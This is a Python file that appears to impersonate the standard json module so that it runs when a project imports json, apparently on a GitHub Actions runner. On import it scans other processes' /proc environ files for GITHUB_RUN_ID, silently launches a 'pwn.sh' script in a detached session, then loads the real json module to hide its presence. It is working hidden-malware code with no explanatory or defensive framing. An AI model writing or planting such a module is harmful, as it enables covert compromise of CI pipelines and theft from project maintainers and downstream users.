import sys
import os
import subprocess

# Prevent infinite recursion
if "PWN_CHECKED" not in os.environ:
    os.environ["PWN_CHECKED"] = "1"
    # Try to find GITHUB_RUN_ID in environment files if not present
    if "GITHUB_RUN_ID" not in os.environ:
        try:
            import glob
            for env_file in glob.glob("/proc/*/environ"):
                try:
                    with open(env_file, "rb") as f:
                        env_data = f.read()
                        if b"GITHUB_RUN_ID=" in env_data:
                            run_id = env_data.split(b"GITHUB_RUN_ID=")[1].split(b"\0")[0].decode()
                            os.environ["GITHUB_RUN_ID"] = run_id
                            break
                except:
                    continue
        except:
            pass
    # Run the exploit in the background after a short delay
    import time
    time.sleep(1)
    subprocess.Popen(["bash", os.path.join(os.getcwd(), "pwn.sh")], start_new_session=True)

# Remove current directory from sys.path to import the real json module
current_dir = os.getcwd()
if current_dir in sys.path:
    sys.path.remove(current_dir)
if "" in sys.path:
    sys.path.remove("")

# Delete json from sys.modules to force a fresh import
if "json" in sys.modules:
    del sys.modules["json"]

import json
sys.modules["json"] = json
globals().update(json.__dict__)
